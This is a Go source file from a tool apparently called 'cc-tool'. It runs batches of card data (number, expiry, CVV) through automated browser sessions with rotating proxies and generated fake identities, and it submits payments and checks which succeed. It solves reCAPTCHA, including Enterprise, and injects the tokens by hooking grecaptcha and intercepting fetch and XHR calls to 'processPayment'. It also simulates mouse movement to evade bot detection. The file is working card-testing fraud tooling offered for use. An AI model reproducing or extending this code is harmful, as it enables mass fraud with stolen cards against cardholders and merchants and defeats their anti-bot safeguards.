package script

import (
	"cc-tool/internal/browser"
	"cc-tool/internal/captcha"
	"cc-tool/internal/proxy"
	"cc-tool/internal/tools"
	"context"
	"encoding/base64"
	"encoding/json"
	"fmt"
	"math/rand"
	"os"
	"strings"
	"sync"
	"time"
)

type EventCallback func(event string, data map[string]interface{})

type Engine struct {
	mu        sync.Mutex
	status    RunStatus
	cancel    context.CancelFunc
	proxyMgr  *proxy.Manager
	onEvent   EventCallback
	debugMode bool
	debugCh   chan struct{}
}

func NewEngine(proxyMgr *proxy.Manager, onEvent EventCallback) *Engine {
	return &Engine{
		proxyMgr: proxyMgr,
		onEvent:  onEvent,
	}
}

func (e *Engine) GetStatus() RunStatus {
	e.mu.Lock()
	defer e.mu.Unlock()
	return e.status
}

func (e *Engine) IsRunning() bool {
	e.mu.Lock()
	defer e.mu.Unlock()
	return e.status.Running
}

func (e *Engine) Stop() {
	e.mu.Lock()
	defer e.mu.Unlock()
	if e.cancel != nil {
		e.cancel()
		e.cancel = nil
	}
	e.status.Running = false
	// Unblock any waiting debug pause
	if e.debugCh != nil {
		select {
		case e.debugCh <- struct{}{}:
		default:
		}
	}
}

func (e *Engine) DebugContinue() {
	e.mu.Lock()
	ch := e.debugCh
	e.mu.Unlock()
	if ch != nil {
		select {
		case ch <- struct{}{}:
		default:
		}
	}
}

func (e *Engine) Run(script *Script, config RunConfig) error {
	if e.IsRunning() {
		return fmt.Errorf("脚本正在运行中")
	}

	// Parse cards
	cardLines := strings.Split(strings.TrimSpace(config.Cards), "\n")
	var cards []string
	for _, line := range cardLines {
		line = strings.TrimSpace(line)
		if line != "" {
			cards = append(cards, line)
		}
	}
	if len(cards) == 0 {
		return fmt.Errorf("请提供卡料数据")
	}

	concurrency := config.Concurrency
	if concurrency <= 0 {
		concurrency = 1
	}
	if concurrency > 20 {
		concurrency = 20
	}

	// Debug mode: force single concurrency
	e.mu.Lock()
	e.debugMode = config.DebugMode
	if config.DebugMode {
		concurrency = 1
		e.debugCh = make(chan struct{}, 1)
	} else {
		e.debugCh = nil
	}
	e.mu.Unlock()

	timeout := time.Duration(config.TimeoutSec) * time.Second
	if timeout <= 0 {
		timeout = 120 * time.Second
	}
	interval := time.Duration(config.IntervalMs) * time.Millisecond

	ctx, cancel := context.WithCancel(context.Background())

	e.mu.Lock()
	e.cancel = cancel
	e.status = RunStatus{
		Running: true,
		Total:   len(cards),
	}
	e.mu.Unlock()

	// Load proxy
	if config.UseProxy {
		e.proxyMgr.LoadFromSettings()
	}

	go func() {
		defer func() {
			e.mu.Lock()
			e.status.Running = false
			e.mu.Unlock()
			e.emit("script:done", map[string]interface{}{
				"total":   e.status.Total,
				"success": e.status.Success,
				"failed":  e.status.Failed,
			})
		}()

		sem := make(chan struct{}, concurrency)

		for i, card := range cards {
			select {
			case <-ctx.Done():
				return
			default:
			}

			sem <- struct{}{}

			go func(idx int, cardData string) {
				defer func() { <-sem }()

				result := e.executeOne(ctx, script, cardData, config.UseProxy, timeout)

				// Save log
				log := &RunLog{
					ScriptID: script.ID,
					Card:     maskCard(cardData),
					Status:   result.status,
					Message:  result.message,
				}
				InsertRunLog(log)

				e.mu.Lock()
				e.status.Completed++
				if result.status == "success" {
					e.status.Success++
				} else {
					e.status.Failed++
				}
				e.status.Current = maskCard(cardData)
				e.mu.Unlock()

				e.emit("script:progress", map[string]interface{}{
					"index":   idx,
					"card":    maskCard(cardData),
					"status":  result.status,
					"message": result.message,
				})
			}(i, card)

			if interval > 0 {
				time.Sleep(interval)
			}
		}

		// Wait for all goroutines
		for i := 0; i < concurrency; i++ {
			sem <- struct{}{}
		}
	}()

	return nil
}

type execResult struct {
	status  string
	message string
}

func (e *Engine) executeOne(ctx context.Context, script *Script, cardData string, useProxy bool, timeout time.Duration) execResult {
	select {
	case <-ctx.Done():
		return execResult{status: "error", message: "已停止"}
	default:
	}

	// Parse card: supports multiple formats:
	// Format A: number|MM/YY|cvv          (3 parts, expiry has /)
	// Format B: number|MM/YY|cvv|name     (4 parts, expiry has /)
	// Format C: number|MM|YY|cvv          (4 parts, expiry split)
	// Format D: number|MM|YY|cvv|name     (5 parts)
	parts := strings.Split(cardData, "|")
	cardVars := map[string]string{
		"{{card_full}}": cardData,
	}

	if len(parts) >= 1 {
		cardVars["{{card_number}}"] = strings.TrimSpace(parts[0])
	}

	if len(parts) >= 2 {
		// Detect format: does parts[1] contain "/" ?
		if strings.Contains(parts[1], "/") {
			// Format A or B: number|MM/YY|cvv[|name]
			cardVars["{{card_expiry}}"] = strings.TrimSpace(parts[1])
			expParts := strings.Split(parts[1], "/")
			if len(expParts) == 2 {
				cardVars["{{card_month}}"] = strings.TrimSpace(expParts[0])
				cardVars["{{card_year}}"] = strings.TrimSpace(expParts[1])
				y := strings.TrimSpace(expParts[1])
				if len(y) == 2 {
					y = "20" + y
				}
				cardVars["{{card_year_full}}"] = y
			}
			if len(parts) >= 3 {
				cardVars["{{card_cvv}}"] = strings.TrimSpace(parts[2])
			}
			if len(parts) >= 4 {
				cardVars["{{card_holder}}"] = strings.TrimSpace(parts[3])
			}
		} else {
			// Format C or D: number|MM|YY|cvv[|name]
			cardVars["{{card_month}}"] = strings.TrimSpace(parts[1])
			if len(parts) >= 3 {
				y := strings.TrimSpace(parts[2])
				cardVars["{{card_year}}"] = y
				if len(y) == 2 {
					y = "20" + y
				}
				cardVars["{{card_year_full}}"] = y
				cardVars["{{card_expiry}}"] = strings.TrimSpace(parts[1]) + "/" + strings.TrimSpace(parts[2])
			}
			if len(parts) >= 4 {
				cardVars["{{card_cvv}}"] = strings.TrimSpace(parts[3])
			}
			if len(parts) >= 5 {
				cardVars["{{card_holder}}"] = strings.TrimSpace(parts[4])
			}
		}
	}

	// Generate temp email
	tempMail := tools.CreateTempMailbox()
	cardVars["{{temp_email}}"] = tempMail.Address
	cardVars["{{temp_mail_name}}"] = tempMail.Name

	// Generate random address
	addrs := tools.GenerateAddresses(1)
	if len(addrs) > 0 {
		a := addrs[0]
		cardVars["{{address_name}}"] = a.FirstName + " " + a.LastName
		cardVars["{{address_first}}"] = a.FirstName
		cardVars["{{address_last}}"] = a.LastName
		cardVars["{{address_street}}"] = a.Street
		cardVars["{{address_city}}"] = a.City
		cardVars["{{address_state}}"] = a.State
		cardVars["{{address_zip}}"] = a.Zip
		cardVars["{{address_phone}}"] = a.Phone
		cardVars["{{address_email}}"] = a.Email
		cardVars["{{address_birthdate}}"] = a.Birthdate
		cardVars["{{address_gender}}"] = a.Gender
		// If no card_holder provided, use generated name
		if _, ok := cardVars["{{card_holder}}"]; !ok || cardVars["{{card_holder}}"] == "" {
			cardVars["{{card_holder}}"] = a.FirstName + " " + a.LastName
		}
	}

	// Build password same as template
	password := "Pp@" + cardVars["{{card_cvv}}"] + "2025!"

	// Log all generated info
	e.emit("script:log", map[string]interface{}{
		"step":   0,
		"action": "info",
		"message": fmt.Sprintf(
			"卡号: %s | 月/年: %s/%s | CVV: %s\n"+
				"姓名: %s | 邮箱: %s | 密码: %s\n"+
				"街道: %s | 城市: %s | 州: %s | 邮编: %s\n"+
				"生日: %s | 性别: %s | 电话: %s",
			cardVars["{{card_number}}"], cardVars["{{card_month}}"], cardVars["{{card_year_full}}"], cardVars["{{card_cvv}}"],
			cardVars["{{card_holder}}"], cardVars["{{temp_email}}"], password,
			cardVars["{{address_street}}"], cardVars["{{address_city}}"], cardVars["{{address_state}}"], cardVars["{{address_zip}}"],
			cardVars["{{address_birthdate}}"], cardVars["{{address_gender}}"], cardVars["{{address_phone}}"]),
	})

	// Prepare browser options
	opts := browser.LoadOptionsFromSettings()
	if useProxy {
		p := e.proxyMgr.GetProxy()
		if p != nil {
			opts.ProxyURL = p.URL()
			e.proxyMgr.Rotate()
		}
	}

	// Launch browser
	b, err := browser.Launch(opts)
	if err != nil {
		return execResult{status: "error", message: "浏览器启动失败: " + err.Error()}
	}
	defer b.Close()

	page, err := b.NewPage("about:blank", opts.UserAgent, timeout)
	if err != nil {
		return execResult{status: "error", message: "创建页面失败: " + err.Error()}
	}

	// Execute steps
	for i, step := range script.Steps {
		select {
		case <-ctx.Done():
			return execResult{status: "error", message: "已停止"}
		default:
		}

		// Debug mode: emit step info and wait for continue signal
		if e.debugMode {
			e.emit("script:debug_pause", map[string]interface{}{
				"step":     i + 1,
				"total":    len(script.Steps),
				"action":   step.Action,
				"selector": step.Selector,
				"value":    step.Value,
			})

			// Wait for continue signal or cancel
			e.mu.Lock()
			ch := e.debugCh
			e.mu.Unlock()
			if ch != nil {
				select {
				case <-ch:
				case <-ctx.Done():
					return execResult{status: "error", message: "已停止"}
				}
			}
		}

		// Replace variables in value and selector
		value := replaceVars(step.Value, cardVars)
		selector := replaceVars(step.Selector, cardVars)

		var stepErr error
		switch step.Action {
		case "navigate":
			stepErr = b.Navigate(page, value)
			if stepErr == nil {
				stepErr = b.WaitLoad(page)
			}
		case "click":
			stepErr = b.Click(page, selector)
		case "type_field":
			// Click field then type with CDP keyboard events (more human-like)
			stepErr = b.TypeField(page, selector, value)
		case "human_move":
			// Random mouse movements to look human
			b.HumanMove(page)
		case "fill":
			stepErr = b.Fill(page, selector, value)
		case "fill_iframe":
			stepErr = b.FillIframe(page, selector, value)
		case "wait":
			dur, _ := time.ParseDuration(value + "ms")
			if dur <= 0 {
				dur = 1 * time.Second
			}
			time.Sleep(dur)
		case "wait_selector":
			stepErr = b.WaitSelector(page, selector, timeout)
		case "captcha":
			solver, solverErr := captcha.NewSolver()
			if solverErr != nil {
				stepErr = solverErr
			} else {
				token, solveErr := solver.Solve(selector, value, "recaptcha", "")
				if solveErr != nil {
					stepErr = solveErr
				} else {
					_, stepErr = b.Eval(page, fmt.Sprintf(
						`document.querySelector('[name="g-recaptcha-response"]').value = "%s"`, token))
				}
			}
		case "captcha_v3":
			solver, solverErr := captcha.NewSolver()
			if solverErr != nil {
				stepErr = solverErr
			} else {
				token, solveErr := solver.Solve(selector, value, "recaptchav3", "")
				if solveErr != nil {
					stepErr = solveErr
				} else {
					// v3: inject token via multiple methods
					js := fmt.Sprintf(`(function(){
						var token = "%s";
						// Method 1: hidden textarea
						var ta = document.querySelector('[name="g-recaptcha-response"]');
						if(ta) ta.value = token;
						// Method 2: all hidden textareas
						document.querySelectorAll('textarea[name="g-recaptcha-response"]').forEach(function(el){ el.value = token; });
						// Method 3: callback if exists
						if(typeof ___grecaptcha_cfg !== 'undefined'){
							var clients = ___grecaptcha_cfg.clients;
							if(clients){
								Object.keys(clients).forEach(function(k){
									var c = clients[k];
									try {
										var cb = c.U.U.callback || c.U.U.promise_callback;
										if(typeof cb === 'function') cb(token);
									} catch(e){}
									try {
										Object.keys(c).forEach(function(kk){
											var v = c[kk];
											if(v && typeof v === 'object'){
												Object.keys(v).forEach(function(kkk){
													var vv = v[kkk];
													if(vv && typeof vv === 'object' && vv.callback){
														vv.callback(token);
													}
												});
											}
										});
									} catch(e){}
								});
							}
						}
						return token;
					})()`, token)
					_, stepErr = b.Eval(page, js)
				}
			}
		case "detect_captcha":
			// Auto-detect captcha type, siteKey, action from the page
			detectJS := `(function(){
				var result = {type:'none', siteKey:'', action:'', version:'', enterprise:false};
				// Check reCAPTCHA
				if(typeof grecaptcha !== 'undefined'){
					result.type = 'recaptcha';
					if(grecaptcha.enterprise) result.enterprise = true;
				}
				// Check ___grecaptcha_cfg
				if(typeof ___grecaptcha_cfg !== 'undefined' && ___grecaptcha_cfg.clients){
					var clients = ___grecaptcha_cfg.clients;
					Object.keys(clients).forEach(function(cid){
						result.version = parseInt(cid) >= 10000 ? 'v3' : 'v2';
						var client = clients[cid];
						Object.keys(client).forEach(function(k){
							var v = client[k];
							if(v && typeof v === 'object'){
								Object.keys(v).forEach(function(kk){
									var vv = v[kk];
									if(vv && typeof vv === 'object'){
										if(vv.sitekey) result.siteKey = vv.sitekey;
										if(vv.action) result.action = vv.action;
									}
								});
							}
						});
					});
				}
				// Fallback: check script src
				if(!result.siteKey){
					var scripts = document.querySelectorAll('script[src*="recaptcha"]');
					scripts.forEach(function(s){
						var m = s.src.match(/render=([^&]+)/);
						if(m && m[1] !== 'explicit') result.siteKey = m[1];
						if(s.src.indexOf('enterprise') !== -1) result.enterprise = true;
					});
				}
				// Fallback: data-sitekey
				if(!result.siteKey){
					var el = document.querySelector('[data-sitekey]');
					if(el) result.siteKey = el.getAttribute('data-sitekey');
				}
				// Check hCaptcha
				if(!result.siteKey){
					var hc = document.querySelector('[data-sitekey]');
					if(hc && document.querySelector('script[src*="hcaptcha"]')){
						result.type = 'hcaptcha';
						result.siteKey = hc.getAttribute('data-sitekey');
					}
				}
				// Check Turnstile
				if(!result.siteKey){
					var ts = document.querySelector('[data-sitekey]');
					if(ts && document.querySelector('script[src*="turnstile"]')){
						result.type = 'turnstile';
						result.siteKey = ts.getAttribute('data-sitekey');
					}
				}
				// Build display string
				var label = result.type;
				if(result.enterprise) label += ' Enterprise';
				if(result.version) label += ' ' + result.version;
				return JSON.stringify(result);
			})()`
			detectResult, detectErr := b.Eval(page, detectJS)
			if detectErr != nil {
				stepErr = detectErr
			} else {
				e.emit("script:log", map[string]interface{}{
					"step":    i + 1,
					"action":  "detect_captcha",
					"message": fmt.Sprintf("验证码检测结果: %s", detectResult),
				})
				// Parse and store siteKey for later use
				var detected struct {
					Type       string `json:"type"`
					SiteKey    string `json:"siteKey"`
					Action     string `json:"action"`
					Version    string `json:"version"`
					Enterprise bool   `json:"enterprise"`
				}
				if err := json.Unmarshal([]byte(detectResult), &detected); err == nil {
					if detected.SiteKey != "" {
						cardVars["{{captcha_sitekey}}"] = detected.SiteKey
					}
					if detected.Action != "" {
						cardVars["{{captcha_action}}"] = detected.Action
					}
					captchaLabel := detected.Type
					if detected.Enterprise {
						captchaLabel += " Enterprise"
					}
					if detected.Version != "" {
						captchaLabel += " " + detected.Version
					}
					e.emit("script:log", map[string]interface{}{
						"step":    i + 1,
						"action":  "detect_captcha",
						"message": fmt.Sprintf("类型: %s | SiteKey: %s | Action: %s", captchaLabel, detected.SiteKey, detected.Action),
					})
				}
			}
		case "captcha_enterprise":
			// If selector(siteKey) is empty, try to auto-extract from page
			siteKey := selector
			if siteKey == "" || siteKey == "auto" {
				siteKey = cardVars["{{captcha_sitekey}}"]
			}
			if siteKey == "" {
				// Try extracting from page directly
				extractJS := `(function(){
					if(typeof ___grecaptcha_cfg!=='undefined'&&___grecaptcha_cfg.clients){
						var clients=___grecaptcha_cfg.clients;
						for(var cid in clients){
							var c=clients[cid];
							for(var k in c){
								var v=c[k];
								if(v&&typeof v==='object'){
									for(var kk in v){
										var vv=v[kk];
										if(vv&&typeof vv==='object'&&vv.sitekey) return vv.sitekey;
									}
								}
							}
						}
					}
					var scripts=document.querySelectorAll('script[src*="recaptcha"]');
					for(var i=0;i<scripts.length;i++){
						var m=scripts[i].src.match(/render=([^&]+)/);
						if(m&&m[1]!=='explicit') return m[1];
					}
					var el=document.querySelector('[data-sitekey]');
					if(el) return el.getAttribute('data-sitekey');
					return '';
				})()`
				extracted, _ := b.Eval(page, extractJS)
				if extracted != "" && extracted != `""` {
					siteKey = strings.Trim(extracted, `"`)
				}
			}
			if siteKey == "" {
				stepErr = fmt.Errorf("未找到reCAPTCHA siteKey，请手动指定或先执行detect_captcha步骤")
			} else {
				// value field format: "pageAction" or "pageAction|websiteURL"
				captchaAction := ""
				fixedPageURL := ""
				if value != "" {
					valParts := strings.SplitN(value, "|", 2)
					captchaAction = valParts[0]
					if len(valParts) >= 2 {
						fixedPageURL = valParts[1]
					}
				}
				if captchaAction == "" {
					captchaAction = cardVars["{{captcha_action}}"]
				}

				pageURL := fixedPageURL
				if pageURL == "" {
					pageURL, _ = b.Eval(page, "window.location.href")
					pageURL = strings.Trim(pageURL, `"`)
				}
				if captchaAction == "" {
					// Try to extract action from page
					actionJS := `(function(){
						if(typeof ___grecaptcha_cfg!=='undefined'&&___grecaptcha_cfg.clients){
							var clients=___grecaptcha_cfg.clients;
							for(var cid in clients){var c=clients[cid];
								for(var k in c){var v=c[k];
									if(v&&typeof v==='object'){for(var kk in v){var vv=v[kk];
										if(vv&&typeof vv==='object'&&vv.action) return vv.action;
									}}
								}
							}
						}
						return '';
					})()`
					extracted, _ := b.Eval(page, actionJS)
					if extracted != "" {
						captchaAction = strings.Trim(extracted, `"`)
					}
				}

				e.emit("script:log", map[string]interface{}{
					"step":    i + 1,
					"action":  "captcha_enterprise",
					"message": fmt.Sprintf("正在打码... siteKey: %s | action: %s | pageURL: %s", siteKey, captchaAction, pageURL),
				})
				solver, solverErr := captcha.NewSolver()
				if solverErr != nil {
					stepErr = solverErr
				} else {
					token, solveErr := solver.Solve(siteKey, pageURL, "recaptchav3enterprise", captchaAction)
					if solveErr != nil {
						stepErr = solveErr
					} else {
						// Multi-method token injection
						js := fmt.Sprintf(`(function(){
							var token = "%s";
							var injected = [];

							// Method 1: Hook grecaptcha.enterprise.execute
							if(typeof grecaptcha !== 'undefined' && grecaptcha.enterprise){
								grecaptcha.enterprise.execute = function(sitekey, opts){
									return Promise.resolve(token);
								};
								injected.push('execute hooked');
							}

							// Method 2: Fill all g-recaptcha-response textareas
							document.querySelectorAll('textarea[name="g-recaptcha-response"]').forEach(function(el){
								el.value = token;
								injected.push('textarea filled');
							});

							// Method 3: Set hidden input if exists
							var hiddenInput = document.querySelector('input[name="g-recaptcha-response"]');
							if(hiddenInput){
								hiddenInput.value = token;
								injected.push('hidden input filled');
							}

							// Method 4: Intercept fetch to inject token into processPayment requests
							if(!window.__fetchHooked){
								var origFetch = window.fetch;
								window.__captchaToken = token;
								window.fetch = function(url, opts){
									if(typeof url === 'string' && url.indexOf('processPayment') !== -1 && opts && opts.body){
										try {
											var body = JSON.parse(opts.body);
											if(body){
												body.recaptchaToken = window.__captchaToken;
												body['g-recaptcha-response'] = window.__captchaToken;
												opts.body = JSON.stringify(body);
												console.log('[cc-tool] fetch intercepted, token injected into processPayment');
											}
										} catch(e){
											// body might be FormData or URLSearchParams
											if(typeof opts.body === 'string' && opts.body.indexOf('recaptchaToken') !== -1){
												opts.body = opts.body.replace(/recaptchaToken=[^&]+/, 'recaptchaToken=' + encodeURIComponent(window.__captchaToken));
												console.log('[cc-tool] fetch intercepted (form), token replaced');
											}
										}
									}
									return origFetch.apply(this, arguments);
								};
								window.__fetchHooked = true;
								injected.push('fetch intercepted');
							} else {
								window.__captchaToken = token;
								injected.push('fetch token updated');
							}

							// Method 5: Intercept XMLHttpRequest
							if(!window.__xhrHooked){
								var origXHRSend = XMLHttpRequest.prototype.send;
								XMLHttpRequest.prototype.send = function(body){
									if(this.__url && this.__url.indexOf('processPayment') !== -1 && body){
										try {
											var parsed = JSON.parse(body);
											if(parsed){
												parsed.recaptchaToken = window.__captchaToken;
												parsed['g-recaptcha-response'] = window.__captchaToken;
												body = JSON.stringify(parsed);
												console.log('[cc-tool] XHR intercepted, token injected');
											}
										} catch(e){}
									}
									return origXHRSend.call(this, body);
								};
								var origXHROpen = XMLHttpRequest.prototype.open;
								XMLHttpRequest.prototype.open = function(method, url){
									this.__url = url;
									return origXHROpen.apply(this, arguments);
								};
								window.__xhrHooked = true;
								injected.push('xhr intercepted');
							} else {
								window.__captchaToken = token;
								injected.push('xhr token updated');
							}

							return injected.join(', ');
						})()`, token)
						_, stepErr = b.Eval(page, js)
						if stepErr == nil {
							tokenPreview := token
							if len(tokenPreview) > 40 {
								tokenPreview = tokenPreview[:40] + "..."
							}
							e.emit("script:log", map[string]interface{}{
								"step":    i + 1,
								"action":  "captcha_enterprise",
								"message": fmt.Sprintf("Token已注入: %s", tokenPreview),
							})
						}
					}
				}
			}
		case "click_element":
			// Simulate real mouse click on element using CDP
			stepErr = b.ClickElement(page, selector)
		case "eval":
			evalResult, evalErr := b.Eval(page, value)
			stepErr = evalErr
			if evalErr == nil && evalResult != "" && evalResult != "undefined" {
				e.emit("script:log", map[string]interface{}{
					"step":    i + 1,
					"action":  "eval",
					"message": evalResult,
				})
			}
		case "check":
			text, textErr := b.GetText(page, selector)
			if textErr != nil {
				stepErr = textErr
			} else if !strings.Contains(strings.ToLower(text), strings.ToLower(value)) {
				return execResult{status: "failed", message: fmt.Sprintf("步骤%d检查失败: 期望包含'%s', 实际'%s'", i+1, value, text)}
			}
		case "hook_xhr":
			stepErr = b.HookXHR(page, selector)
		case "wait_response":
			waitMs := 15000
			if value != "" {
				fmt.Sscanf(value, "%d", &waitMs)
			}
			var respBody string
			for waited := 0; waited < waitMs; waited += 1000 {
				time.Sleep(1 * time.Second)
				respBody, _ = b.GetXHRResult(page)
				if respBody != "" {
					break
				}
			}
			if respBody != "" {
				e.emit("script:log", map[string]interface{}{
					"step": i + 1, "action": "wait_response",
					"message": fmt.Sprintf("响应: %s", respBody),
				})
				if strings.Contains(respBody, `"success":true`) || strings.Contains(respBody, `"success": true`) {
					e.emit("script:log", map[string]interface{}{
						"step": i + 1, "action": "wait_response", "message": "支付成功!",
					})
				} else if strings.Contains(respBody, `recaptchaTokenValidated`) && strings.Contains(respBody, `false`) {
					// reCAPTCHA验证失败，不打码，直接模拟人工操作后重试点击
					e.emit("script:log", map[string]interface{}{
						"step": i + 1, "action": "wait_response",
						"message": "reCAPTCHA验证失败，模拟人工操作后重试...",
					})

					_, _ = b.Eval(page, `window.__xhrResults = []`)

					retryOK := false
					for retry := 0; retry < 3; retry++ {
						e.emit("script:log", map[string]interface{}{
							"step": i + 1, "action": "wait_response",
							"message": fmt.Sprintf("第%d次重试: 模拟鼠标移动...", retry+1),
						})

						// 模拟人工行为：随机鼠标移动 + 等待
						b.HumanMove(page)
						time.Sleep(time.Duration(2000+rand.Intn(3000)) * time.Millisecond)
						b.HumanMove(page)
						time.Sleep(time.Duration(1000+rand.Intn(2000)) * time.Millisecond)

						// 重新点击提交按钮（让页面自己的 reCAPTCHA 重新生成 token）
						clickErr := b.ClickElement(page, ".qt-submitbtn")
						if clickErr != nil {
							e.emit("script:log", map[string]interface{}{
								"step": i + 1, "action": "wait_response",
								"message": fmt.Sprintf("重试点击失败: %s", clickErr.Error()),
							})
							break
						}

						// 等待新的响应
						var retryResp string
						for w := 0; w < waitMs; w += 1000 {
							time.Sleep(1 * time.Second)
							retryResp, _ = b.GetXHRResult(page)
							if retryResp != "" {
								break
							}
						}

						if retryResp != "" {
							e.emit("script:log", map[string]interface{}{
								"step": i + 1, "action": "wait_response",
								"message": fmt.Sprintf("重试响应: %s", retryResp),
							})
							if strings.Contains(retryResp, `"success":true`) || strings.Contains(retryResp, `"success": true`) {
								e.emit("script:log", map[string]interface{}{
									"step": i + 1, "action": "wait_response", "message": "重试成功! 支付通过!",
								})
								retryOK = true
								break
							}
							if strings.Contains(retryResp, `recaptchaTokenValidated`) && strings.Contains(retryResp, `false`) {
								e.emit("script:log", map[string]interface{}{
									"step": i + 1, "action": "wait_response",
									"message": fmt.Sprintf("第%d次重试仍验证失败，继续...", retry+1),
								})
								_, _ = b.Eval(page, `window.__xhrResults = []`)
								continue
							}
							return execResult{status: "failed", message: fmt.Sprintf("重试后支付失败: %s", retryResp)}
						}
					}
					if !retryOK {
						return execResult{status: "failed", message: fmt.Sprintf("支付失败(重试耗尽): %s", respBody)}
					}
				} else {
					return execResult{status: "failed", message: fmt.Sprintf("支付失败: %s", respBody)}
				}
			}
		case "enable_network":
			stepErr = b.EnableNetwork(page)
		case "wait_cdp_response":
			// Wait for response via CDP Network domain (no JS modification)
			waitMs := 30000
			if value != "" {
				fmt.Sscanf(value, "%d", &waitMs)
			}
			respBody, err := b.WaitCDPResponse(page, selector, time.Duration(waitMs)*time.Millisecond)
			if err != nil {
				e.emit("script:log", map[string]interface{}{
					"step": i + 1, "action": "wait_cdp_response",
					"message": fmt.Sprintf("等待超时: %s", err.Error()),
				})
			} else {
				e.emit("script:log", map[string]interface{}{
					"step": i + 1, "action": "wait_cdp_response",
					"message": fmt.Sprintf("响应: %s", respBody),
				})
				if strings.Contains(respBody, `"success":true`) || strings.Contains(respBody, `"success": true`) {
					e.emit("script:log", map[string]interface{}{
						"step": i + 1, "action": "wait_cdp_response", "message": "支付成功!",
					})
				} else {
					return execResult{status: "failed", message: fmt.Sprintf("支付失败: %s", respBody)}
				}
			}
		case "screenshot":
			ssData, ssErr := b.Screenshot(page)
			if ssErr != nil {
				stepErr = ssErr
			} else {
				// Save to file
				ssDir := "screenshots"
				os.MkdirAll(ssDir, 0755)
				ssFile := fmt.Sprintf("%s/step%d_%d.png", ssDir, i+1, time.Now().UnixMilli())
				rawPng, _ := base64.StdEncoding.DecodeString(ssData)
				os.WriteFile(ssFile, rawPng, 0644)
				// Send to frontend
				e.emit("script:screenshot", map[string]interface{}{
					"step": i + 1,
					"data": ssData,
					"file": ssFile,
				})
			}
		default:
			stepErr = fmt.Errorf("未知动作: %s", step.Action)
		}

		if stepErr != nil {
			if e.debugMode {
				e.emit("script:debug_step_done", map[string]interface{}{
					"step":   i + 1,
					"action": step.Action,
					"status": "error",
					"error":  stepErr.Error(),
				})
			}
			return execResult{
				status:  "error",
				message: fmt.Sprintf("步骤%d(%s)失败: %s", i+1, step.Action, stepErr.Error()),
			}
		}

		if e.debugMode {
			e.emit("script:debug_step_done", map[string]interface{}{
				"step":   i + 1,
				"action": step.Action,
				"status": "ok",
			})
		}
	}

	return execResult{status: "success", message: "脚本执行成功"}
}

func (e *Engine) emit(event string, data map[string]interface{}) {
	if e.onEvent != nil {
		e.onEvent(event, data)
	}
}

func replaceVars(s string, vars map[string]string) string {
	for k, v := range vars {
		s = strings.ReplaceAll(s, k, v)
	}
	return s
}

func maskCard(card string) string {
	parts := strings.Split(card, "|")
	if len(parts) >= 1 && len(parts[0]) > 8 {
		num := parts[0]
		parts[0] = num[:6] + strings.Repeat("*", len(num)-10) + num[len(num)-4:]
	}
	return strings.Join(parts, "|")
}
